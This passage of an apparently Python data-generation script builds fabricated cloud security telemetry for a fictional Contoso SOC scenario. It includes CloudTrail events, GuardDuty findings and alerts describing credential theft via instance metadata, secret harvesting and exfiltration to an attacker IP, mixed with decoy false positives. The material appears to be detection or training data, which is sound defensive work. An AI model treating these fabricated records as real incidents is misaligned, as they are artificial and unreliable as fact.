            "AwsRegion": "us-east-1",
            "VpcId": "vpc-0contoso01",
        })
    for idx in range(60):
        vpc_rows.append({
            "TimeGenerated": ago(hours=(idx % 12) + 1, minutes=(idx * 3) % 55),
            "Version": 2,
            "AccountId": "123456789012",
            "InterfaceId": VICTIM_ENI if idx % 2 == 0 else "eni-0db99887",
            "InstanceId": VICTIM_INSTANCE_ID if idx % 2 == 0 else "i-0db54321",
            "SrcIpAddr": "10.24.1.10" if idx % 2 == 0 else VICTIM_AWS_IP,
            "DstIpAddr": VICTIM_AWS_IP if idx % 2 == 0 else "10.24.12.50",
            "SrcPortNumber": 49000 + idx,
            "DstPortNumber": 8443 if idx % 2 == 0 else 5432,
            "Protocol": 6,
            "Packets": 42,
            "Bytes": 18400,
            "Action": "ACCEPT",
            "LogStatus": "OK",
            "AwsRegion": "us-east-1",
            "VpcId": "vpc-0contoso01",
        })

    # ------------------------------------------------------------------ 2. AWSCloudTrail
    cloudtrail_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=2, minutes=58),
            "EventName": "GetCallerIdentity",
            "EventSource": "sts.amazonaws.com",
            "AwsRegion": "us-east-1",
            "SourceIpAddress": ATTACKER_IP,
            "UserAgent": "aws-cli/2.17.4 Python/3.12.4 Linux/x86_64",
            "UserIdentityType": "AssumedRole",
            "UserIdentityArn": VICTIM_ROLE_ARN,
            "UserIdentityUserName": "ProdWorkerRole",
            "UserIdentityAccessKeyId": "ASIAXYZPRODWORKER01",
            "SessionMfaAuthenticated": "false",
            "RequestParameters": {},
            "ResponseElements": {"account": "123456789012", "arn": f"arn:aws:sts::123456789012:assumed-role/ProdWorkerRole/{VICTIM_INSTANCE_ID}"},
            "ErrorCode": "",
            "ErrorMessage": "",
            "RecipientAccountId": "123456789012",
            "ReadOnly": True,
        },
        {
            "TimeGenerated": ago(hours=2, minutes=56),
            "EventName": "ListBuckets",
            "EventSource": "s3.amazonaws.com",
            "AwsRegion": "us-east-1",
            "SourceIpAddress": ATTACKER_IP,
            "UserAgent": "aws-cli/2.17.4 Python/3.12.4 Linux/x86_64",
            "UserIdentityType": "AssumedRole",
            "UserIdentityArn": VICTIM_ROLE_ARN,
            "UserIdentityUserName": "ProdWorkerRole",
            "UserIdentityAccessKeyId": "ASIAXYZPRODWORKER01",
            "SessionMfaAuthenticated": "false",
            "RequestParameters": {},
            "ResponseElements": {"buckets": ["contoso-customer-exports", "contoso-backups-archive", "contoso-app-assets"]},
            "ErrorCode": "",
            "ErrorMessage": "",
            "RecipientAccountId": "123456789012",
            "ReadOnly": True,
        },
        {
            "TimeGenerated": ago(hours=2, minutes=54),
            "EventName": "ListSecrets",
            "EventSource": "secretsmanager.amazonaws.com",
            "AwsRegion": "us-east-1",
            "SourceIpAddress": ATTACKER_IP,
            "UserAgent": "aws-cli/2.17.4 Python/3.12.4 Linux/x86_64",
            "UserIdentityType": "AssumedRole",
            "UserIdentityArn": VICTIM_ROLE_ARN,
            "UserIdentityUserName": "ProdWorkerRole",
            "UserIdentityAccessKeyId": "ASIAXYZPRODWORKER01",
            "SessionMfaAuthenticated": "false",
            "RequestParameters": {"maxResults": 50},
            "ResponseElements": {},
            "ErrorCode": "",
            "ErrorMessage": "",
            "RecipientAccountId": "123456789012",
            "ReadOnly": True,
        },
        {
            "TimeGenerated": ago(hours=2, minutes=52),
            "EventName": "GetSecretValue",
            "EventSource": "secretsmanager.amazonaws.com",
            "AwsRegion": "us-east-1",
            "SourceIpAddress": ATTACKER_IP,
            "UserAgent": "aws-cli/2.17.4 Python/3.12.4 Linux/x86_64",
            "UserIdentityType": "AssumedRole",
            "UserIdentityArn": VICTIM_ROLE_ARN,
            "UserIdentityUserName": "ProdWorkerRole",
            "UserIdentityAccessKeyId": "ASIAXYZPRODWORKER01",
            "SessionMfaAuthenticated": "false",
            "RequestParameters": {"secretId": "prod/contoso-entra-sync"},
            "ResponseElements": {"name": "prod/contoso-entra-sync", "versionStage": "AWSCURRENT"},
            "ErrorCode": "",
            "ErrorMessage": "",
            "RecipientAccountId": "123456789012",
            "ReadOnly": True,
        },
        {
            "TimeGenerated": ago(hours=2, minutes=50),
            "EventName": "PutRolePolicy",
            "EventSource": "iam.amazonaws.com",
            "AwsRegion": "us-east-1",
            "SourceIpAddress": ATTACKER_IP,
            "UserAgent": "aws-cli/2.17.4 Python/3.12.4 Linux/x86_64",
            "UserIdentityType": "AssumedRole",
            "UserIdentityArn": VICTIM_ROLE_ARN,
            "UserIdentityUserName": "ProdWorkerRole",
            "UserIdentityAccessKeyId": "ASIAXYZPRODWORKER01",
            "SessionMfaAuthenticated": "false",
            "RequestParameters": {"roleName": "ProdWorkerRole", "policyName": "AdminEscalate"},
            "ResponseElements": {},
            "ErrorCode": "AccessDenied",
            "ErrorMessage": "User is not authorized to perform: iam:PutRolePolicy",
            "RecipientAccountId": "123456789012",
            "ReadOnly": False,
        },
    ]
    # 12 S3 GetObject calls on s3://contoso-customer-exports from 198.51.100.77
    for shard in range(1, 13):
        cloudtrail_rows.append({
            "TimeGenerated": ago(hours=2, minutes=48 - shard),
            "EventName": "GetObject",
            "EventSource": "s3.amazonaws.com",
            "AwsRegion": "us-east-1",
            "SourceIpAddress": ATTACKER_IP,
            "UserAgent": "aws-cli/2.17.4 Python/3.12.4 Linux/x86_64",
            "UserIdentityType": "AssumedRole",
            "UserIdentityArn": VICTIM_ROLE_ARN,
            "UserIdentityUserName": "ProdWorkerRole",
            "UserIdentityAccessKeyId": "ASIAXYZPRODWORKER01",
            "SessionMfaAuthenticated": "false",
            "RequestParameters": {
                "bucketName": "contoso-customer-exports",
                "bucketUri": "s3://contoso-customer-exports",
                "key": f"exports/customer-records-part-{shard:02d}.parquet",
            },
            "ResponseElements": {},
            "ErrorCode": "",
            "ErrorMessage": "",
            "RecipientAccountId": "123456789012",
            "ReadOnly": True,
        })
    # Nightly BackupRole S3 enumeration & backup calls (30 rows over 10 days -> Rule Tuner FPs)
    for day in range(1, 11):
        for step_idx, ev_name in enumerate(("ListBuckets", "GetBucketLocation", "GetObject")):
            cloudtrail_rows.append({
                "TimeGenerated": ago(days=day, hours=2, minutes=step_idx * 2),
                "EventName": ev_name,
                "EventSource": "s3.amazonaws.com",
                "AwsRegion": "us-east-1",
                "SourceIpAddress": "10.24.99.15",
                "UserAgent": "aws-sdk-go/1.51.0 NightlyBackupRunner/3.2",
                "UserIdentityType": "AssumedRole",
                "UserIdentityArn": BACKUP_ROLE_ARN,
                "UserIdentityUserName": "BackupRole",
                "UserIdentityAccessKeyId": "ASIABACKUPNIGHTLY01",
                "SessionMfaAuthenticated": "false",
                "RequestParameters": {
                    "bucketName": "contoso-backups-archive",
                    "key": f"nightly/db-dump-d{day:02d}.bak.gz",
                },
                "ResponseElements": {},
                "ErrorCode": "",
                "ErrorMessage": "",
                "RecipientAccountId": "123456789012",
                "ReadOnly": True,
            })
    # Legitimate baseline ProdWorkerRole & TerraformDeployRole calls (18 rows)
    for idx in range(18):
        cloudtrail_rows.append({
            "TimeGenerated": ago(hours=(idx * 3) + 4, minutes=12),
            "EventName": "GetSecretValue" if idx % 3 == 0 else "DescribeInstances",
            "EventSource": "secretsmanager.amazonaws.com" if idx % 3 == 0 else "ec2.amazonaws.com",
            "AwsRegion": "us-east-1",
            "SourceIpAddress": VICTIM_AWS_IP if idx % 2 == 0 else "52.94.133.10",
            "UserAgent": "aws-sdk-java/2.25.10 Linux/6.1",
            "UserIdentityType": "AssumedRole",
            "UserIdentityArn": VICTIM_ROLE_ARN if idx % 2 == 0 else "arn:aws:iam::123456789012:role/TerraformDeployRole",
            "UserIdentityUserName": "ProdWorkerRole" if idx % 2 == 0 else "TerraformDeployRole",
            "UserIdentityAccessKeyId": "ASIAINTERNALWORK01",
            "SessionMfaAuthenticated": "true",
            "RequestParameters": {"secretId": "prod/rds-app-credentials"} if idx % 3 == 0 else {},
            "ResponseElements": {},
            "ErrorCode": "",
            "ErrorMessage": "",
            "RecipientAccountId": "123456789012",
            "ReadOnly": True,
        })

    # ------------------------------------------------------------------ 3. AWSGuardDuty, SecurityAlert, SecurityIncident
    guardduty_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=3, minutes=20),
            "FindingId": "gd-finding-4821-01",
            "ActivityType": "Recon:EC2/PortProbeUnprotectedPort",
            "Title": f"Unprotected port 8443 on {VICTIM_INSTANCE_ID} is being probed by {ATTACKER_IP}.",
            "Description": f"EC2 instance {VICTIM_INSTANCE_ID} ({VICTIM_HOST}) received 1,390 probe attempts and 30 connections from {ATTACKER_IP}.",
            "Severity": 2.3,
            "SeverityLabel": "Low",
            "AccountId": "123456789012",
            "AwsRegion": "us-east-1",
            "ResourceType": "Instance",
            "InstanceId": VICTIM_INSTANCE_ID,
            "RemoteIpAddress": ATTACKER_IP,
            "LocalIpAddress": VICTIM_AWS_IP,
            "UserIdentityArn": "",
        },
        {
            "TimeGenerated": ago(hours=2, minutes=55),
            "FindingId": "gd-finding-4821-02",
            "ActivityType": "UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS",
            "Title": f"Credentials for EC2 role ProdWorkerRole ({VICTIM_INSTANCE_ID}) used from external IP {ATTACKER_IP}.",
            "Description": f"Temporary STS credentials minted for {VICTIM_INSTANCE_ID} were invoked outside AWS from {ATTACKER_IP}.",
            "Severity": 8.5,
            "SeverityLabel": "High",
            "AccountId": "123456789012",
            "AwsRegion": "us-east-1",
            "ResourceType": "AccessKey",
            "InstanceId": VICTIM_INSTANCE_ID,
            "RemoteIpAddress": ATTACKER_IP,
            "LocalIpAddress": VICTIM_AWS_IP,
            "UserIdentityArn": VICTIM_ROLE_ARN,
        },
        {
            "TimeGenerated": ago(hours=2, minutes=40),
            "FindingId": "gd-finding-4821-03",
            "ActivityType": "Exfiltration:S3/ObjectRead.Unusual",
            "Title": f"Unusual S3 GetObject volume on contoso-customer-exports by ProdWorkerRole from {ATTACKER_IP}.",
            "Description": "Role ProdWorkerRole downloaded 12 parquet shards from s3://contoso-customer-exports from an anomalous external IP.",
            "Severity": 7.4,
            "SeverityLabel": "High",
            "AccountId": "123456789012",
            "AwsRegion": "us-east-1",
            "ResourceType": "S3Bucket",
            "InstanceId": VICTIM_INSTANCE_ID,
            "RemoteIpAddress": ATTACKER_IP,
            "LocalIpAddress": VICTIM_AWS_IP,
            "UserIdentityArn": VICTIM_ROLE_ARN,
        },
    ]
    for day in range(1, 11):
        guardduty_rows.append({
            "TimeGenerated": ago(days=day, hours=2, minutes=5),
            "FindingId": f"gd-finding-backup-{day:02d}",
            "ActivityType": "Discovery:S3/BucketEnumeration",
            "Title": "S3 bucket enumeration observed from BackupRole.",
            "Description": "Nightly backup job enumerated buckets in account 123456789012.",
            "Severity": 2.0,
            "SeverityLabel": "Low",
            "AccountId": "123456789012",
            "AwsRegion": "us-east-1",
            "ResourceType": "S3Bucket",
            "InstanceId": "i-0backup001",
            "RemoteIpAddress": "10.24.99.15",
            "LocalIpAddress": "10.24.99.15",
            "UserIdentityArn": BACKUP_ROLE_ARN,
        })

    cloudpivot_alerts: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=3, minutes=18),
            "SystemAlertId": "alert-cp-01",
            "AlertName": "Recon:EC2/PortProbeUnprotectedPort",
            "DisplayName": f"AWS GuardDuty: PortProbeUnprotectedPort on {VICTIM_HOST} ({VICTIM_AWS_IP})",
            "AlertSeverity": "Low",
            "Status": "New",
            "ProductName": "AWS GuardDuty",
            "VendorName": "Amazon Web Services",
            "ProviderName": "AWSGuardDuty",
            "Description": f"External IP {ATTACKER_IP} probed 1,390 ports and established 30 sessions on TCP/8443 to {VICTIM_AWS_IP} ({VICTIM_ENI}).",
            "CompromisedEntity": VICTIM_HOST,
            "Tactics": "Reconnaissance, InitialAccess",
            "Techniques": "T1595, T1190",
            "Entities": [
                {"Type": "ip", "Address": ATTACKER_IP},
                {"Type": "ip", "Address": VICTIM_AWS_IP},
                {"Type": "host", "HostName": VICTIM_HOST},
                {"Type": "cloudresource", "ResourceId": VICTIM_INSTANCE_ID},
            ],
            "ExtendedProperties": {"IncidentNumber": 4821, "SourceIpAddress": ATTACKER_IP, "InterfaceId": VICTIM_ENI},
        },
        {
            "TimeGenerated": ago(hours=3, minutes=2),
            "SystemAlertId": "alert-cp-02",
            "AlertName": "EC2 IMDSv1 Credential Harvest via cURL",
            "DisplayName": f"Suspicious IMDSv1 Role Token Fetch on {VICTIM_HOST}",
            "AlertSeverity": "High",
            "Status": "New",
            "ProductName": "Microsoft Defender for Endpoint",
            "VendorName": "Microsoft",
            "ProviderName": "MDATP",
            "Description": f"Java worker on {VICTIM_HOST} spawned curl targeting 169.254.169.254 IAM security-credentials for ProdWorkerRole.",
            "CompromisedEntity": VICTIM_HOST,
            "Tactics": "CredentialAccess",
            "Techniques": "T1552.005",
            "Entities": [
                {"Type": "host", "HostName": VICTIM_HOST},
                {"Type": "ip", "Address": VICTIM_AWS_IP},
                {"Type": "cloudresource", "ResourceId": VICTIM_ROLE_ARN},
            ],
            "ExtendedProperties": {"IncidentNumber": 4821, "RoleArn": VICTIM_ROLE_ARN},
        },
        {
            "TimeGenerated": ago(hours=2, minutes=54),
            "SystemAlertId": "alert-cp-03",
            "AlertName": "UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS",
            "DisplayName": f"AWS GuardDuty: EC2 Instance Role ProdWorkerRole Used from {ATTACKER_IP}",
            "AlertSeverity": "High",
            "Status": "New",
            "ProductName": "AWS GuardDuty",
            "VendorName": "Amazon Web Services",
            "ProviderName": "AWSGuardDuty",
            "Description": f"ProdWorkerRole credentials stolen from {VICTIM_INSTANCE_ID} invoked Secrets Manager GetSecretValue (prod/contoso-entra-sync) and S3 GetObject from {ATTACKER_IP}.",
            "CompromisedEntity": VICTIM_ROLE_ARN,
            "Tactics": "CredentialAccess, Collection, Exfiltration",
            "Techniques": "T1078.004, T1530",
            "Entities": [
                {"Type": "ip", "Address": ATTACKER_IP},
                {"Type": "cloudresource", "ResourceId": VICTIM_ROLE_ARN},
                {"Type": "cloudresource", "ResourceId": "s3://contoso-customer-exports"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4821, "SourceIpAddress": ATTACKER_IP, "SecretId": "prod/contoso-entra-sync"},
        },
        {
            "TimeGenerated": ago(hours=2, minutes=12),
            "SystemAlertId": "alert-cp-04",
            "AlertName": "Password Spray Followed by Anomalous Token Sign-In",
            "DisplayName": f"Entra ID Brute Force & Token Sign-In for {VICTIM_UPN} from Threat Intel IP {ATTACKER_IP}",
            "AlertSeverity": "High",
            "Status": "New",
            "ProductName": "Microsoft Sentinel",
            "VendorName": "Microsoft",
            "ProviderName": "ScheduledAlertRule",
            "Description": f"18 failed sign-ins (50126) followed by successful Azure CLI sign-in and non-interactive token replay for VIP user {VICTIM_UPN} from {ATTACKER_IP}.",
            "CompromisedEntity": VICTIM_UPN,
            "Tactics": "CredentialAccess, InitialAccess, LateralMovement",
            "Techniques": "T1110, T1078, T1550.001",
            "Entities": [
                {"Type": "account", "Name": "alex", "UPNSuffix": "contoso.com", "UserPrincipalName": VICTIM_UPN},
                {"Type": "ip", "Address": ATTACKER_IP},
            ],
            "ExtendedProperties": {"IncidentNumber": 4821, "SourceIpAddress": ATTACKER_IP, "UserPrincipalName": VICTIM_UPN},
        },
        {
            "TimeGenerated": ago(hours=1, minutes=38),
            "SystemAlertId": "alert-cp-05",
            "AlertName": "Suspicious Azure Key Vault SecretGet Burst",
            "DisplayName": f"Key Vault Secret Harvesting on {KEYVAULT_NAME} by {VICTIM_UPN} ({ATTACKER_IP})",
            "AlertSeverity": "High",
            "Status": "New",
            "ProductName": "Microsoft Defender for Key Vault",
            "VendorName": "Microsoft",
            "ProviderName": "AzureSecurityCenter",
            "Description": f"Principal {VICTIM_UPN} enumerated subscriptions from {ATTACKER_IP} and executed rapid SecretGet operations on {KEYVAULT_NAME}.",
            "CompromisedEntity": KEYVAULT_NAME,
            "Tactics": "CredentialAccess, Discovery",
            "Techniques": "T1555.006, T1580",
            "Entities": [
                {"Type": "account", "UserPrincipalName": VICTIM_UPN},
                {"Type": "ip", "Address": ATTACKER_IP},
                {"Type": "host", "HostName": JUMP_HOST},
                {"Type": "cloudresource", "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-nonprod/providers/Microsoft.KeyVault/vaults/{KEYVAULT_NAME}"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4821, "VaultName": KEYVAULT_NAME},
        },
        {
            "TimeGenerated": ago(hours=1, minutes=30),
            "SystemAlertId": "alert-cp-06",
            "AlertName": "Threat Intelligence Indicator Match — IP Address",
            "DisplayName": f"Defender TI Indicator Hit on {ATTACKER_IP}",
            "AlertSeverity": "High",
            "Status": "New",
            "ProductName": "Microsoft Sentinel",
            "VendorName": "Microsoft",
            "ProviderName": "ThreatIntelligence",
            "Description": f"Traffic and sign-in telemetry matched active Threat Intelligence indicator {ATTACKER_IP} (Confidence 94, C2 / Cloud Credential Harvester).",
            "CompromisedEntity": ATTACKER_IP,
            "Tactics": "CommandAndControl",
            "Techniques": "T1071",
            "Entities": [{"Type": "ip", "Address": ATTACKER_IP}],
            "ExtendedProperties": {"IncidentNumber": 4821, "Indicator": ATTACKER_IP},
        },
    ]

    other_alerts: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=5, minutes=10),
            "SystemAlertId": "alert-4819-01",
            "AlertName": "Impossible Travel Sign-In Activity",
            "DisplayName": "Impossible Travel Sign-In Activity — marcus@contoso.com",
            "AlertSeverity": "Medium",
            "Status": "New",
            "ProductName": "Microsoft Entra ID Protection",
            "VendorName": "Microsoft",
            "ProviderName": "IPC",
            "Description": "Sign-in from Singapore 22 minutes after corporate VPN sign-in in New York for marcus@contoso.com.",
            "CompromisedEntity": "marcus@contoso.com",
            "Tactics": "InitialAccess",
            "Techniques": "T1078",
            "Entities": [
                {"Type": "account", "UserPrincipalName": "marcus@contoso.com"},
                {"Type": "ip", "Address": "198.51.100.204"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4819},
        },
        {
            "TimeGenerated": ago(days=2, hours=2, minutes=50),
            "SystemAlertId": "alert-s3-tp-4814",
            "AlertName": "Suspicious AWS S3 Enumeration",
            "DisplayName": f"Suspicious AWS S3 Enumeration by ProdWorkerRole ({ATTACKER_IP})",
            "AlertSeverity": "Low",
            "Status": "Resolved",
            "ProductName": "Microsoft Sentinel",
            "VendorName": "Microsoft",
            "ProviderName": "ScheduledAlertRule",
            "Description": f"AWS S3 ListBuckets + GetObject burst from {ATTACKER_IP}.",
            "CompromisedEntity": VICTIM_ROLE_ARN,
            "Tactics": "Discovery, Collection",
            "Techniques": "T1619, T1530",
            "Entities": [
                {"Type": "ip", "Address": ATTACKER_IP},
                {"Type": "cloudresource", "ResourceId": VICTIM_ROLE_ARN},
            ],
            "ExtendedProperties": {"IncidentNumber": 4814, "RoleArn": VICTIM_ROLE_ARN},
        },
    ]
    # 10 FalsePositive alerts for Suspicious AWS S3 Enumeration (Incidents #4805..#4813 + #4815)
    fp_incident_numbers = [4805, 4806, 4807, 4808, 4809, 4810, 4811, 4812, 4813, 4815]
    for idx, inc_num in enumerate(fp_incident_numbers, start=1):
        other_alerts.append({
            "TimeGenerated": ago(days=idx, hours=2, minutes=8),
            "SystemAlertId": f"alert-s3-fp-{inc_num}",
            "AlertName": "Suspicious AWS S3 Enumeration",
            "DisplayName": "Suspicious AWS S3 Enumeration by BackupRole (10.24.99.15)",
            "AlertSeverity": "Low",
            "Status": "Dismissed",
            "ProductName": "Microsoft Sentinel",
            "VendorName": "Microsoft",
            "ProviderName": "ScheduledAlertRule",
            "Description": "Scheduled nightly BackupRole listed buckets and read archive objects.",
            "CompromisedEntity": BACKUP_ROLE_ARN,
            "Tactics": "Discovery, Collection",
            "Techniques": "T1619, T1530",
            "Entities": [
                {"Type": "ip", "Address": "10.24.99.15"},
                {"Type": "cloudresource", "ResourceId": BACKUP_ROLE_ARN},
            ],
            "ExtendedProperties": {"IncidentNumber": inc_num, "RoleArn": BACKUP_ROLE_ARN},
        })

    # Additional multi-cloud, SaaS, runtime & historical alerts (spanning 50m to 115d ago)
    other_alerts.extend([
        {
            "TimeGenerated": ago(minutes=52),
            "SystemAlertId": "alert-4824-oauth-exfil",
            "AlertName": "Anomalous OAuth Token Replay & Executive SharePoint Bulk Download",
            "DisplayName": "Executive SharePoint Exfiltration & OAuth Session Replay — ciso@contoso.com",
            "AlertSeverity": "High",
            "Status": "New",
            "ProductName": "Microsoft Defender for Cloud Apps",
            "VendorName": "Microsoft",
            "ProviderName": "MCAS",
            "Description": "VIP executive account ciso@contoso.com replayed an OAuth session from anonymous proxy 198.51.100.133 and downloaded 14 confidential Board & M&A files.",
            "CompromisedEntity": "ciso@contoso.com",
            "Tactics": "CredentialAccess, Collection, Exfiltration",
            "Techniques": "T1528, T1550.001, T1530",
            "Entities": [
                {"Type": "account", "UserPrincipalName": "ciso@contoso.com"},
                {"Type": "ip", "Address": "198.51.100.133"},
                {"Type": "cloudresource", "ResourceId": "https://contoso.sharepoint.com/sites/BoardConfidential"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4824, "SourceIpAddress": "198.51.100.133"},
        },
        {
            "TimeGenerated": ago(hours=4, minutes=15),
            "SystemAlertId": "alert-4823-k8s-cmdlauncher",
            "AlertName": "AWS GuardDuty & Kubernetes Runtime Privileged Exec",
            "DisplayName": "Privileged Container cmdLauncher Execution & Image Digest Drift",
            "AlertSeverity": "High",
            "Status": "New",
            "ProductName": "AWS GuardDuty",
            "VendorName": "Amazon Web Services",
            "ProviderName": "AWSGuardDuty",
            "Description": f"Container workload payments-worker on {VICTIM_HOST} spawned privileged cmdLauncher binary with unverified image digest from 198.51.100.133.",
            "CompromisedEntity": VICTIM_HOST,
            "Tactics": "Execution, PrivilegeEscalation",
            "Techniques": "T1059.004, T1611",
            "Entities": [
                {"Type": "host", "HostName": VICTIM_HOST},
                {"Type": "ip", "Address": "198.51.100.133"},
                {"Type": "cloudresource", "ResourceId": "eks://prod-us-east-1/payments-ns/payments-worker-7c9d"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4823},
        },
        {
            "TimeGenerated": ago(hours=20, minutes=10),
            "SystemAlertId": "alert-4822-gcp-sakey",
            "AlertName": "GCP Service Account Key Creation Followed by BigQuery Export",
            "DisplayName": "GCP IAM CreateServiceAccountKey & BigQuery Bulk Table Export",
            "AlertSeverity": "Medium",
            "Status": "New",
            "ProductName": "Google Cloud Security Command Center",
            "VendorName": "Google Cloud",
            "ProviderName": "GCPAuditLogs",
            "Description": f"External IP {ATTACKER_IP} created an exported JSON key for prod-bq-exporter@contoso-analytics-prod.iam.gserviceaccount.com and initiated a BigQuery extract job.",
            "CompromisedEntity": "prod-bq-exporter@contoso-analytics-prod.iam.gserviceaccount.com",
            "Tactics": "Persistence, Exfiltration",
            "Techniques": "T1098.001, T1537",
            "Entities": [
                {"Type": "account", "UserPrincipalName": "prod-bq-exporter@contoso-analytics-prod.iam.gserviceaccount.com"},
                {"Type": "ip", "Address": ATTACKER_IP},
                {"Type": "cloudresource", "ResourceId": "projects/contoso-analytics-prod/datasets/customer_ledger"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4822},
        },
        {
            "TimeGenerated": ago(days=6, hours=3, minutes=12),
            "SystemAlertId": "alert-4817-asep-runkey",
            "AlertName": "Windows ASEP Registry Run-Key Persistence",
            "DisplayName": f"Suspicious Run-Key Persistence Added on {JUMP_HOST}",
            "AlertSeverity": "High",
            "Status": "Resolved",
            "ProductName": "Microsoft Defender for Endpoint",
            "VendorName": "Microsoft",
            "ProviderName": "MDATP",
            "Description": f"PowerShell modified HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\AzureSyncHelper on {JUMP_HOST} to launch a hidden beacon script.",
            "CompromisedEntity": JUMP_HOST,
            "Tactics": "Persistence, Execution",
            "Techniques": "T1547.001, T1059.001",
            "Entities": [
                {"Type": "host", "HostName": JUMP_HOST},
                {"Type": "account", "UserPrincipalName": "ops-admin@contoso.com"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4817},
        },
        {
            "TimeGenerated": ago(days=48, hours=4),
            "SystemAlertId": "alert-4792-panos-c2",
            "AlertName": "Palo Alto PAN-OS Outbound C2 Beaconing Over Port 9443",
            "DisplayName": "Periodic TLS Beaconing from DMZ Worker to 198.51.100.141:9443",
            "AlertSeverity": "High",
            "Status": "Resolved",
            "ProductName": "Palo Alto Networks PAN-OS",
            "VendorName": "Palo Alto Networks",
            "ProviderName": "CommonSecurityLog",
            "Description": "60-second jittered TLS outbound beacon observed across fw-dc-01 to known C2 endpoint 198.51.100.141:9443; host reimaged and egress blocked.",
            "CompromisedEntity": "dmz-webhook-01",
            "Tactics": "CommandAndControl",
            "Techniques": "T1071.001, T1571",
            "Entities": [
                {"Type": "host", "HostName": "dmz-webhook-01"},
                {"Type": "ip", "Address": "198.51.100.141"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4792},
        },
        {
            "TimeGenerated": ago(days=115, hours=2),
            "SystemAlertId": "alert-4740-purpleteam",
            "AlertName": "Purple-Team Kerberoasting & AKS Pod Exec Exercise",
            "DisplayName": "Q3 Authorized Purple-Team Kerberoasting & AKS Exec Simulation",
            "AlertSeverity": "High",
            "Status": "Resolved",
            "ProductName": "Microsoft Sentinel",
            "VendorName": "Microsoft",
            "ProviderName": "ScheduledAlertRule",
            "Description": "Authorized Q3 purple-team adversary simulation exercising RC4 SPN ticket requests and AKS pod exec telemetry validation.",
            "CompromisedEntity": "purple-runner-01",
            "Tactics": "CredentialAccess, Execution",
            "Techniques": "T1558.003, T1609",
            "Entities": [
                {"Type": "host", "HostName": "purple-runner-01"},
                {"Type": "account", "UserPrincipalName": "svc-purple-sim@contoso.com"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4740},
        },
    ])

    other_alerts.extend([
        {
            "TimeGenerated": ago(minutes=16),
            "SystemAlertId": "alert-4825-imds-mi",
            "AlertName": "Suspicious Azure IMDS Managed Identity Token Harvest via curl on vm00001",
            "AlertSeverity": "High",
            "Description": f"Defender for Endpoint detected curl querying 169.254.169.254/metadata/identity/oauth2/token for Key Vault & Storage scopes on {AZURE_VM_HOST} ({AZURE_VM_IP}).",
            "ProviderName": "MDATP",
            "ProductName": "Microsoft Defender for Endpoint",
            "Tactics": "CredentialAccess",
            "Techniques": "T1552.005",
            "CompromisedEntity": AZURE_VM_HOST,
            "Status": "New",
            "Entities": [
                {"Type": "host", "HostName": AZURE_VM_HOST},
                {"Type": "ip", "Address": AZURE_VM_IP},
                {"Type": "ip", "Address": ATTACKER_IP},
            ],
            "ExtendedProperties": {"IncidentNumber": 4825, "ManagedIdentity": AZURE_VM_MI_NAME},
        },
        {
            "TimeGenerated": ago(minutes=9),
            "SystemAlertId": "alert-4825-blob-kv-exfil",
            "AlertName": "Anomalous Azure Key Vault SecretGet & 176 MB StorageBlobLogs Bulk Exfiltration",
            "AlertSeverity": "High",
            "Description": f"Managed Identity {AZURE_VM_MI_NAME} retrieved 3 production secrets from {AZURE_PROD_KV} and downloaded 176 MB of finance/KYC/SQL blobs from {AZURE_PROD_STORAGE} before POSTing archive to {ATTACKER_IP}:8443.",
            "ProviderName": "AzureSecurityCenter",
            "ProductName": "Microsoft Defender for Cloud",
            "Tactics": "Collection, Exfiltration",
            "Techniques": "T1530, T1041",
            "CompromisedEntity": AZURE_PROD_STORAGE,
            "Status": "New",
            "Entities": [
                {"Type": "host", "HostName": AZURE_VM_HOST},
                {"Type": "ip", "Address": ATTACKER_IP},
                {"Type": "azure-resource", "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.Storage/storageAccounts/{AZURE_PROD_STORAGE}"},
                {"Type": "azure-resource", "ResourceId": f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.KeyVault/vaults/{AZURE_PROD_KV}"},
            ],
            "ExtendedProperties": {"IncidentNumber": 4825, "ExfilBytes": 184549376},
        },
    ])

    security_alert_rows = cloudpivot_alerts + other_alerts

    incident_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=5),
            "IncidentNumber": 4825,
            "IncidentName": "00000000-0000-4000-8000-000000004825",
            "Title": f"Azure Crown-Jewel Intrusion: VM {AZURE_VM_HOST} Managed Identity Theft & 176 MB Blob/Vault Exfiltration",
            "Description": (
                f"Active intrusion in progress on production Azure Linux VM {AZURE_VM_HOST} ({AZURE_VM_IP}): "
                f"attacker executed 7 curl commands against Azure IMDS to harvest {AZURE_VM_MI_NAME} OAuth2 tokens, "
                f"read 3 production secrets from {AZURE_PROD_KV}, staged 176 MB from {AZURE_PROD_STORAGE} "
                f"(payroll-q4-2026-us.parquet, customer-kyc-passport-archive.tar.gz, azure-prod-sql-delta-20261126.bak), "
                f"and exfiltrated /tmp/.cache/exfil-bundle-q4.tar.gz over HTTPS to {ATTACKER_IP}:8443."
            ),
            "Severity": "High",
            "Status": "Active",
            "Classification": "",
            "ClassificationReason": "",
            "ClassificationComment": "",
            "Owner": {"userPrincipalName": "soc-lead@contoso.com", "assignedTo": "SOC Tier-2 Lead"},
            "AlertIds": ["alert-4825-imds-mi", "alert-4825-blob-kv-exfil"],
            "Labels": [{"labelName": "AzureProd"}, {"labelName": "Exfiltration"}, {"labelName": "CrownJewel"}],
            "FirstActivityTime": ago(minutes=25),
            "LastActivityTime": ago(minutes=4),
            "CreatedTime": ago(minutes=16),
            "LastModifiedTime": ago(minutes=4),
            "ClosedTime": "",
            "AdditionalData": {
